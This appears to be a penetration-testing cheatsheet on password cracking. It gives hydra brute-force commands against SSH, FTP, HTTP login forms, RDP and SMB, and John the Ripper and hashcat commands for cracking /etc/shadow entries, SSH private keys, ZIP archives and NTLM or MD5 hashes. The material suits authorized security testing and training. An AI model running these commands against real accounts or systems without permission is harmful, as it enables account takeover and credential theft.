# Password Cracking (`hydra`, `john`, `hashcat`)

> **Category:** Tools & Cheatsheets  
> **Use Case:** Online login brute-forcing and offline hash cracking

---

## 1. `hydra` (Online Brute-Force)

```bash
# SSH brute-force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10

# FTP brute-force (user list + password list)
hydra -L users.txt -P passwords.txt ftp://192.168.1.10

# HTTP POST Form brute-force
hydra -l admin -P passwords.txt 192.168.1.10 http-post-form "/login.php:user=^USER^&pass=^PASS^:F=Invalid"

# RDP / SMB
hydra -l administrator -P passwords.txt rdp://192.168.1.10
hydra -L users.txt -P passwords.txt smb://192.168.1.10
```

---

## 2. `john` (John the Ripper — Offline Cracking)

```bash
# Crack with wordlist
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Specify hash format (e.g., raw-md5, raw-sha256, nt)
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Crack /etc/shadow (combine passwd + shadow first)
unshadow /etc/passwd /etc/shadow > unshadowed.txt
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt

# Crack SSH private key / ZIP / RAR
ssh2john id_rsa > id_rsa.hash && john --wordlist=rockyou.txt id_rsa.hash
zip2john secret.zip > zip.hash && john --wordlist=rockyou.txt zip.hash

# Show cracked passwords
john --show hashes.txt
```

---

## 3. `hashcat` (GPU-Accelerated Offline Cracking)

```bash
# Common modes (-m): 0=MD5, 100=SHA1, 1400=SHA256, 1000=NTLM, 1800=sha512crypt, 3200=bcrypt
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt

# Show cracked results
hashcat -m 0 hashes.txt --show
```
